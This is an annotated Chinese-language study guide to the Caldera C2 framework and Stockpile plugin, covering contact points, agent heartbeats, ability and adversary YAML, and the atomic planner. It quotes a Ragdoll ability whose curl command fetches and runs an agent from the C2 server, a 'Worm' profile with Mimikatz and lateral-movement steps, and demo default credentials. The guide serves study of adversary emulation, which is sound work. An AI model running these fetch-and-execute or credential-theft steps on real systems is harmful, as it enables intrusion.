# Caldera 能力链、接触点与 adversary 配置注释

本文整理 `Caldera/`（Apache Caldera 核心仓库）与 `Stockpile/`（其 TTP 插件仓库，与 Caldera 固定提交所锁定的子模块提交一致）中与 C2 通道和能力链相关的原文与代码片段。固定提交见文末；代码块为摘录并加本库注释，其余内容为自行整理，未在本机安装、启动服务器或运行任何 agent 与能力。

## Caldera 的角色与组成

`Caldera/README.md` 第 13–17 行说明框架由两部分组成：核心系统（本仓库，含异步 C2 服务器、REST API 与 Web 界面）和插件仓库（扩展核心能力）。第 26–48 行列出的默认插件中，与本目录直接相关的是 `sandcat`（默认 agent）、`stockpile`（技术与 profile 仓库）、`manx`（shell 与反向 shell 载荷）、`access`、`builder` 等。第 199–201 行的 Security 小节原文建议把 Caldera 部署在受控网络、不要暴露到互联网，并说明其 Web 界面只有基础认证与安全特性，未经过强化与充分渗透测试；第 209 行提示 2025-02-17 披露的 CVE-2025-27364 已在 v5.1.0+ 修复。

`Caldera/.gitmodules` 第 4–6 行把 `plugins/stockpile` 指向 `https://github.com/mitre/stockpile.git`；Caldera 提交在 git 树中锁定该子模块为 `996ec41cd1c5d1c7cc09e620fc55dabe5aefd9cc`，与本文归档的 Stockpile 提交相同。Caldera 自身仓库不含 `data/abilities` 内容（只有 `.gitkeep`），能力与 adversary 的实际内容来自 Stockpile 的 `data/` 目录（Stockpile README 第 3–6 行）。Caldera 的使用文档托管在 readthedocs（README 第 20 行链接），不在本仓库内，因此本文对机制的解释以仓库源码与 README 为准。

## 默认配置中的接触点

`Caldera/conf/default.yml` 第 1–26 行是核心接触点与凭据相关配置；下面的值全部是上游演示默认值，**不是可复用的部署凭据**，部署时应替换并限制访问：

```yaml
# 摘自 Caldera/conf/default.yml 第 1–26 行
ability_refresh: 60                 # 重新加载 abilities 的周期（秒）
client_max_size_mb: 25              # aiohttp 客户端请求体上限，影响大文件上传/回传（配合 contact_svc/API）
api_upload_max_size_mb: 25          # API 上传上限
api_key_blue: BLUEADMIN123          # 蓝方 API key 的仓库默认值；上游演示值，部署必须替换
api_key_red: ADMIN123               # 红方 API key 的仓库默认值；同上
app.contact.dns.domain: mycaldera.caldera  # DNS 接触点认定负责的父域（contact_dns.py 第 19 行读取）
app.contact.dns.socket: 0.0.0.0:8853       # DNS 监听地址:端口（contact_dns.py 第 25 行读取）
app.contact.ftp.host: 0.0.0.0       # FTP 接触点监听地址
app.contact.ftp.port: 2222
app.contact.ftp.pword: caldera      # FTP 演示口令
app.contact.ftp.server.dir: ftp_dir
app.contact.ftp.user: caldera_user
app.contact.gist: API_KEY           # GitHub Gist 接触点占位值
app.contact.html: /weather          # HTML 接触点路径；经 HTML 接触点通信的 agent（如 Ragdoll）用它做轮询
app.contact.http: http://0.0.0.0:8888  # HTTP 接触点基址；能力里的 #{server} 与 #{app.contact.http} 与之相关
app.contact.slack.api_key: SLACK_TOKEN # Slack 占位值
app.contact.slack.bot_id: SLACK_BOT_ID
app.contact.slack.channel_id: SLACK_CHANNEL_ID
app.contact.tcp: 0.0.0.0:7010       # 原生 TCP 接触点
app.contact.tunnel.ssh.host_key_file: REPLACE_WITH_KEY_FILE_PATH        # SSH 隧道主机密钥文件占位
app.contact.tunnel.ssh.host_key_passphrase: REPLACE_WITH_KEY_FILE_PASSPHRASE
app.contact.tunnel.ssh.socket: 0.0.0.0:8022
app.contact.tunnel.ssh.user_name: sandcat
app.contact.tunnel.ssh.user_password: s4ndc4t!   # SSH 隧道演示口令
app.contact.udp: 0.0.0.0:7011       # UDP 接触点
app.contact.websocket: 0.0.0.0:7012 # WebSocket 接触点
```

同文件其余部分定义：认证处理模块、`crypt_salt`/`encryption_key`（占位/演示值，用于数据加密）、会话有效期、`exfil_dir`、`host`/`port`、默认 planner（`objects.planners.default: atomic`，第 33 行）、启用的插件列表（第 34–44 行）、`reachable_host_traits`（第 46–48 行）、`users` 默认口令（第 60–65 行）。风险条件：把这些默认口令或示例 key 原样用于任何可达网络，相当于把 C2 管理面交给任何读到仓库的人。

接触点实现分布在 `Caldera/app/contacts/`：HTTP 用 aiohttp 路由 `POST /beacon`（[contact_http.py](Caldera/app/contacts/contact_http.py) 第 17–18 行）；DNS 用 `asyncio.DatagramProtocol` 监听并在父域下承载分片消息（[contact_dns.py](Caldera/app/contacts/contact_dns.py) 第 13–31、247–265 行）；TCP 用 `asyncio.start_server` 并每 20 秒刷新会话（[contact_tcp.py](Caldera/app/contacts/contact_tcp.py) 第 25–58 行）；UDP 读取 JSON 后按 `tag` 分发给 handler（[contact_udp.py](Caldera/app/contacts/contact_udp.py) 第 39–47 行）；WebSocket 按路径前缀匹配 handler（[contact_websocket.py](Caldera/app/contacts/contact_websocket.py) 第 37–43 行）。FTP、Gist、Slack、HTML 和 SSH 隧道同样在 `app/contacts/` 内，各自从上述 `app.contact.*` 键取配置。

## Agent 心跳与指令下发

HTTP 接触点只负责协议适配，核心逻辑在 `ContactService.handle_heartbeat`。先看入口（`Caldera/app/contacts/contact_http.py` 第 20–38 行）：

```python
# 摘自 Caldera/app/contacts/contact_http.py 第 20–38 行
async def _beacon(self, request):
    try:
        profile = json.loads(self.contact_svc.decode_bytes(await request.read()))  # 读取请求体，按当前配置解密/解码后解析为 JSON
        profile['paw'] = profile.get('paw')                      # paw 是 agent 的唯一标识；首次上线时由 agent 生成
        profile['contact'] = profile.get('contact', self.name)   # 允许 agent 声明接触点，缺省为 http
        agent, instructions = await self.contact_svc.handle_heartbeat(**profile)  # 新 agent 登记或旧 agent 更新，并取回待执行指令
        response = dict(paw=agent.paw,
                        sleep=await agent.calculate_sleep(),      # 服务器按 sleep_min/sleep_max 计算本次睡眠秒数
                        watchdog=agent.watchdog,                  # 看门狗开关，agent 侧据此决定是否监控自身进程
                        instructions=json.dumps([json.dumps(i.display) for i in instructions]))  # 指令列表做二次 JSON 编码
        if agent.pending_contact != agent.contact:                # 服务器给 agent 指定了新的接触点
            response['new_contact'] = agent.pending_contact
            self.log.debug('Sending agent instructions to switch from C2 channel %s to %s' % (agent.contact, agent.pending_contact))
        if agent.executor_change_to_assign:                       # 运行中切换 executor
            response['executor_change'] = agent.assign_pending_executor_change()
        return web.Response(text=self.contact_svc.encode_string(json.dumps(response)))  # 按配置编码后返回
    except Exception as e:
        self.log.error('Malformed beacon: %s' % e)                # 解析或处理失败的请求只记录错误，不返回指令
```

再看核心状态处理（`Caldera/app/service/contact_svc.py` 第 57–93 行）：

```python
# 摘自 Caldera/app/service/contact_svc.py 第 57–93 行
@report                                   # 装饰器把本次下发的指令记录到 self.report[接触点]，用于 /report 展示
async def handle_heartbeat(self, **kwargs):
    results = kwargs.pop('results', [])   # agent 顺带上报的上一批指令执行结果
    old_paw = kwargs.get('paw')
    if old_paw:
        kwargs['paw'] = await self._sanitize_paw(old_paw)  # 只保留字母数字、点、下划线、连字符，防路径/注入字符（第 106–112 行）
    for agent in await self.get_service('data_svc').locate('agents', dict(paw=kwargs.get('paw', None))):
        await agent.heartbeat_modification(**kwargs)  # 已知 agent：刷新 last_seen、接触点等字段
        for result in results:                        # 逐条保存执行结果
            await self._save(Result(**result))
            operation = await self.get_service('app_svc').find_op_with_link(result['id'])
            ...                                       # 触发 link 完成事件，供 planner 推进后续步骤（第 72–74 行）
        if results:
            return agent, []                          # 本次是“带结果的心跳”，不再同时下发新指令
        return agent, await self._get_instructions(agent)  # 否则取出该 agent 等待执行的 link 作为指令
    agent = await self.get_service('data_svc').store(     # 未知 paw：首次上线，创建 Agent 记录
        Agent.load(dict(sleep_min=self.get_config(name='agents', prop='sleep_min'),
                        sleep_max=self.get_config(name='agents', prop='sleep_max'),
                        watchdog=self.get_config(name='agents', prop='watchdog'),
                        **kwargs))
    )
    await self._add_agent_to_operation(agent)             # 加入未结束的 operation（或按实现创建）
    await agent.bootstrap(data_svc)                       # 执行 agents.yml 的 bootstrap_abilities
    ...
    return agent, await self._get_instructions(agent)     # 首包直接带回待执行指令
```

`_get_instructions`（同文件第 175–198 行）的筛选条件值得注意：只挑 `finish=None` 的未结束 operation 中、`paw` 匹配且 `status == EXECUTE` 的 link，以及 `agent.links` 中尚未 `collect` 的 link；转换指令时把 `link.cleanup` 为真时的 payload/upload 清空（清理步骤不重复投递载荷），并把 `delete_payload` 等字段一并带上。可观察含义：一次心跳能否拿到指令由 operation 是否结束、link 状态与是否已 collect 共同决定；某一环状态不对，表现就是“agent 在线但不再收到新指令”。

心跳节奏由 `conf/agents.yml` 控制（`Caldera/conf/agents.yml` 第 1–12 行）：

```yaml
# 摘自 Caldera/conf/agents.yml 第 1–12 行
bootstrap_abilities:              # 新 agent 首次上线时由 agent.bootstrap 直接下发的引导能力
- 43b3754c-def4-4699-a673-1d85648fda6a   # 首次上线时直接下发的引导能力；对应 Stockpile defense-evasion 下 “Avoid logs”（T1070.003，阻止终端记录命令历史）
implant_name: splunkd             # 生成/下载载荷时的默认文件名，伪装为系统服务名
architecture: amd64               # 默认目标架构
sleep_max: 60                     # 心跳睡眠上限（秒），calculate_sleep 在此范围内取值
sleep_min: 30                     # 心跳睡眠下限（秒）
untrusted_timer: 90               # 标记 agent 为不可信前的超时时间（相对心跳周期）
watchdog: 0                       # 看门狗开关：0 关闭；启用后 agent 侧自监控，进程被结束时尝试重启
deployments:                      # 默认部署的载荷类型
  - 2f34977d-9558-4c12-abad-349716777c6b #54ndc47（Sandcat，经由沙箱/接触点工作）
  - 356d1722-7784-40c4-822b-0cf864b0b36d #Manx（反向 shell 载荷）
  - 0ab383be-b819-41bf-91b9-1bd4404d83bf #Ragdoll（经 HTML 接触点的 Python agent，见 Stockpile 能力）
```

输入前提：上述 `43b3754c…`、`0ab383be…` 等 id 必须能在已启用的插件（Stockpile 等）中找到对应能力，否则引导或部署时会因找不到能力而跳过或失败（adversary 校验中也有同类告警，见 `c_adversary.verify`）。

## 能力（ability）YAML 的字段与执行语义

`Caldera/app/objects/c_ability.py` 第 14–46 行的 `AbilitySchema` 定义了一个能力文件可出现的字段：`ability_id`（输入键 `id` 由 `fix_id` 重命名）、`tactic`、`technique_name`、`technique_id`、`name`、`description`、`executors`、`requirements`、`privilege`、`repeatable`、`buckets`、`additional_info`、`access`、`singleton`、`plugin`、`delete_payload`；`technique` 键被映射为 `technique_name`（第 42–46 行）。`Ability.__init__`（第 64–89 行）把 `delete_payload` 默认设为 true，把其余未知键并入 `additional_info`。Stockpile 能力 YAML 里的 `platforms` 与 `technique.attack_id` 属于插件解析层处理的字段，不完全等同于此核心 schema。

实际示例：Stockpile 中 `tactic: command-and-control` 的 Ragdoll 能力（`Stockpile/data/abilities/command-and-control/0ab383be-b819-41bf-91b9-1bd4404d83bf.yml` 第 1–27 行）：

```yaml
# 摘自 Stockpile/data/abilities/command-and-control/0ab383be-b819-41bf-91b9-1bd4404d83bf.yml
- id: 0ab383be-b819-41bf-91b9-1bd4404d83bf   # 能力唯一 id；adversary、bootstrap_abilities、deployments 都靠它引用
  name: Ragdoll                            # 人读名称，同时是日志/报告里出现的步骤名
  description: A Python agent which communicates via the HTML contact  # 说明该能力会落地一个经 HTML 接触点通信的 Python agent
  tactic: command-and-control              # ATT&CK 战术；用于按 tactic 查询与展示
  technique:                               # 对应 ATT&CK 技术
    attack_id: T1071.001                   # Application Layer Protocol: Web Protocols
    name: "Application Layer Protocol: Web Protocols"
  platforms:                               # 按目标平台给命令；Caldera 只会挑与 agent 平台匹配的 executor
    darwin:
      sh:                                  # executor 名称：sh（Linux/macOS）
        command: |
          server="#{app.contact.http}";    # 变量替换：#{app.contact.http} 取自 Caldera 配置，此处即 HTTP 接触点基址
          curl -s -X POST -H "file:ragdoll.py" -H "platform:darwin" $server/file/download > ragdoll.py;  # 从服务器 /file/download 拉取 payload 文件
          pip install requests beautifulsoup4;   # 依赖：目标机需有 pip 且可联网安装（或已缓存），否则失败
          python ragdoll.py -W $server#{app.contact.html}  # 以 HTML 接触点 URL 启动 agent；-W 为 Ragdoll 参数
        cleanup: |
          pkill -f ragdoll                  # 清理动作：按命令行匹配结束进程（链路 cleanup 时才下发）
    linux:
      sh:
        command: |
          server="#{app.contact.http}";
          curl -s -X POST -H "file:ragdoll.py" -H "platform:linux" $server/file/download > ragdoll.py;
          pip install requests beautifulsoup4;
          python ragdoll.py -W $server#{app.contact.html}
        cleanup: |
          pkill -f ragdoll
```

输入前提与预期行为：执行该能力的 agent 需要能访问 `#{app.contact.http}` 的 `/file/download`，目标机有 `curl`、`pip` 且能安装 `requests`/`beautifulsoup4`，有 `python` 可执行文件；之后由 Ragdoll 经 `app.contact.html`（默认 `/weather`）轮询。风险条件：`pip install` 依赖外网或镜像源，离线环境会失败并暴露在进程日志中；`pkill -f ragdoll` 匹配范围较宽，同机其他命令行含 `ragdoll` 的进程也会被结束；该 YAML 会在目标上创建 `ragdoll.py` 并在 cleanup 中未删除该文件（只杀进程）。

其他 `command-and-control` 能力用到了不同的变量与二进制来源，例如 `60f63260-39bb-4136-87a0-b6c2dca799fc.yml` 从 GitHub 下载 PowerShell 6.2.2 MSI，并在命令行使用 `#{location}`、`#{server}`、`#{group}` 启动 agent；`9647fabe-acd9-44e8-a874-186125705142.yml` 使用 `#{nonstandard.port.listener}` 和 `#{nonstandard.port.number}`，这些 `#{...}` 均来自 operation 或说明文件（`Stockpile/data/sources/*.yml`）里的事实（facts）。缺少相应 fact 时替换不会发生或指令无法按预期执行，查阅时应同时查看对应 source/ability 说明。

## Adversary 文件与 atomic ordering

`Caldera/app/objects/c_adversary.py` 第 12–30 行的 `AdversarySchema` 字段为 `adversary_id`（输入 `id` 映射而来）、`name`、`description`、`atomic_ordering`、`objective`、`tags`、`plugin`。第 32–42 行保留对旧式 `phases` 的兼容：若只有 `phases`，会按阶段展开成扁平的 `atomic_ordering`，两者不能同时出现。第 62–71 行 `__init__` 在未给 `objective` 时使用默认目标 `495a9828-cab1-44dd-a0ca-66e58177d8cc`（第 9 行）。第 87–99 行 `verify` 会对找不到的 ability id 与 objective 发出告警并回退默认目标。

一个多步骤示例（`Stockpile/data/adversaries/78e7504d-968f-477d-8806-4d6c04b94431.yml` 第 1–23 行）：

```yaml
# 摘自 Stockpile/data/adversaries/78e7504d-968f-477d-8806-4d6c04b94431.yml 第 1–23 行
id: 78e7504d-968f-477d-8806-4d6c04b94431    # adversary（原 profile）唯一 id
name: Worm
description: Move laterally any way possible
atomic_ordering:                            # 有序的 ability id 列表；planner 按此顺序推进各 agent 的可执行步骤
# Initial discovery
  - 02de522f-7e0a-4544-8afc-0c195f400f5f # ssh parse
  - 422526ec-27e9-429a-995b-c686a29561a4 # ssh
  - 530e47c6-8592-42bf-91df-c59ffbd8541b # find admin shares
  - 85341c8c-4ecb-4579-8f53-43e3e91d7617 # arp -a
  - baac2c6d-4652-4b7e-ab0a-f1bf246edd12 # Invoke-Mimikatz
# Get FQDNs and Hostname
  - fdf8bf36-797f-4157-805b-fe7c1c6fc903 # nbtstat hostname lookup
  - fa4ed735-7006-4451-a578-b516f80e559f # nslookup names
# Copy remotely
  - aa6ec4dd-db09-4925-b9b9-43adeb154686 # Net use
  - 65048ec1-f7ca-49d3-9410-10813e472b30 # SMB copy
  - 4908fdc4-74fc-4d7c-8935-26d11ad26a8d # WinRM and SCP
# Remote exec
  - ece5dde3-d370-4c20-b213-a1f424aa8d03 # WMI exec
  - 41bb2b7a-75af-49fd-bd15-6c827df25921 # WinRM start
  - 10a9d979-e342-418a-a9b0-002c483e0fa6 # SSH remote
```

注释为原文件自带。该文件第 1 行的 `---` 与 `id:` 顺序与其它 adversary 文件略有不同（部分文件用 `adversary_id:` 或先写 `name`），说明解析依赖 marshmallow schema 的键映射而不是固定排版。

## 从 adversary 到可执行 link：atomic planner 与状态机

`Caldera/app/planners/atomic.py` 第 1–42 行给出默认 planner 的完整循环：

```python
# 摘自 Caldera/app/planners/atomic.py 第 1–42 行
class LogicalPlanner:

    def __init__(self, operation, planning_svc, stopping_conditions=()):
        self.operation = operation
        self.planning_svc = planning_svc
        self.stopping_conditions = stopping_conditions   # 调用方传入的停止条件；planner 自身保存，是否检查由基类流程决定
        self.stopping_condition_met = False
        self.state_machine = ['atomic']                  # 只有一个状态，反复执行 atomic
        self.next_bucket = 'atomic'                      # 为 None 时 planner 结束

    async def execute(self):
        await self.planning_svc.execute_planner(self)

    async def atomic(self):
        links_to_use = []
        for agent in self.operation.agents:              # 每个 agent 每轮最多推进一个 link
            possible_agent_links = await self._get_links(agent=agent)
            next_link = await self._get_next_atomic_link(possible_agent_links)
            if next_link:
                links_to_use.append(await self.operation.apply(next_link))  # apply 会计算命令、生成 link 并排入队列
        if links_to_use:
            await self.operation.wait_for_links_completion(links_to_use)    # 阻塞等待这些 link 完成，再进入下一轮
        else:
            self.next_bucket = None                     # 没有可执行 link：退出 planner

    async def _get_links(self, agent=None):
        return await self.planning_svc.get_links(operation=self.operation, agent=agent)

    # Given list of links, returns the link that appears first in the adversary's atomic ordering.
    async def _get_next_atomic_link(self, links):
        abil_id_to_link = dict()
        for link in links:
            abil_id_to_link[link.ability.ability_id] = link
        candidate_ids = set(abil_id_to_link.keys())
        for ab_id in self.operation.adversary.atomic_ordering:  # 按 adversary 中书写顺序取第一个“当前可用”的能力
            if ab_id in candidate_ids:
                return abil_id_to_link[ab_id]
```

要点：多个 agent 并行时每个 agent 各取自己可用的下一个能力；顺序由 `atomic_ordering` 决定，而不是按队列到达顺序；若当前能力因平台/事实不满足而不在 `get_links` 结果里，会跳到列表中下一个可用能力。前一步未完成时 `wait_for_links_completion` 会等，因此清理或超时会直接影响后续步骤节奏。

link 的状态定义在 `Caldera/app/objects/secondclass/c_link.py` 第 120–128 行，决定“步骤是否算结束、能否被忽略”：

```python
# 摘自 Caldera/app/objects/secondclass/c_link.py 第 120–128 行
def states(self):
    return dict(HIGH_VIZ=-5,     # 高可见性步骤：planner/操作视图可据此降低噪声或提示
                UNTRUSTED=-4,    # 依赖的 agent 已不可信（例如超过 untrusted_timer 未心跳）
                EXECUTE=-3,      # 默认初值：等待执行或等待 agent 取走
                DISCARD=-2,      # 已丢弃
                PAUSE=-1,        # 暂停
                SUCCESS=0,       # agent 返回 exit_code 0
                ERROR=1,         # 执行报错
                TIMEOUT=124)     # 超时（沿用 shell 超时码 124 的含义）
```

同文件第 221–226 行的 `can_ignore` 只把 `DISCARD` 与 `HIGH_VIZ` 视为可忽略，`is_finished` 则包括 `DISCARD`、`SUCCESS`、`ERROR`、`TIMEOUT` 等终态；因此“步骤是否算结束”取决于 planner 查询用的判断，不能只看状态码正负。`Caldera/app/utility/rule_set.py` 第 15–23、32–40、70–75 行提供事实过滤：对每条 fact 找 `trait` 相同的规则，先按 IP/CIDR 规则匹配，再按 `re.match` 正则匹配，`RuleAction.DENY` 则该 fact 不进入后续规划结果。也就是说 operation 的可达面可以被事实规则收窄，而不是所有发现到的主机都会继续执行。

## 能力与事实的补充文件

- `Stockpile/data/sources/2ccb822c-088a-4664-8976-91be8879bc1d.yml` 是“Exfil Operation”的事实模板，用注释逐项说明 `linux.included.extensions`、`windows.included.extensions`、`file.sensitive.content`、`file.last.accessed` 等 `trait: value` 的格式与取值约定（第 5–40 行）。`#{github.user.name}`、`#{github.access.token}`、`#{dropbox.api.key}` 等变量在执行时由操作者填写的事实提供；**这些 YAML 中没有真实令牌**，归档也不应填入真实令牌。
- `Stockpile/data/payloads/70632d81-bb39-40dd-bfba-cfd1f8196eb6.yml` 登记 Stockpile 的 `standard_payloads`、`special_payloads`（如 `minidump.go` 指向 `stockpile_svc.dynamically_compile`）和 `extensions`（`.donut` 处理器）。本库只收录该描述 YAML 与 Stockpile 的规划/需求代码，**未收录** `payloads/` 下的 exe、dll、PowerShell 脚本等载荷文件。
- `Stockpile/app/planners/` 与 `app/requirements/` 是 Stockpile 插件提供的可选 planner 与 requirement 实现（如 `batch.py`、`buckets.py`、`guided.py`、`reachable.py`、`paw_provenance.py`），由 `conf/default.yml` 的 `objects.planners.default` 或 operation 选择；本文未逐行注解，保留原文件供检索。

## 出处与许可

- Apache Caldera（incubating）：https://github.com/mitre/caldera （README 徽章与归属已指向 `apache/caldera`），固定提交 `c6de8f6ae31e4913e7fe7903cf04e6923bb0296b`，取得时间 2026-12-20，许可 Apache-2.0（见 [Caldera/LICENSE](Caldera/LICENSE)、[Caldera/NOTICE](Caldera/NOTICE)，NOTICE 写明 “Apache Caldera, Copyright 2026 The Apache Software Foundation”）。
- Stockpile：https://github.com/mitre/stockpile ，固定提交 `996ec41cd1c5d1c7cc09e620fc55dabe5aefd9cc`，取得时间 2026-12-20，许可 Apache-2.0（见 [Stockpile/LICENSE](Stockpile/LICENSE)），`VERSION.txt` 为 `2.9.0-70f4d5475f63faec164aeaf9f49d8ad7`。
- 未收录：插件物理文件（`plugins/*` 子模块内容）、Caldera 的 `static/`、`templates/` 前端资源、测试数据集、Stockpile 的 `payloads/` 二进制与脚本、`gui/` 前端及 readthedocs 文档站。
- 本文为自行整理的导读与注释，非上游文档；未在本机安装或运行 Caldera、Stockpile、agent 或任何能力。
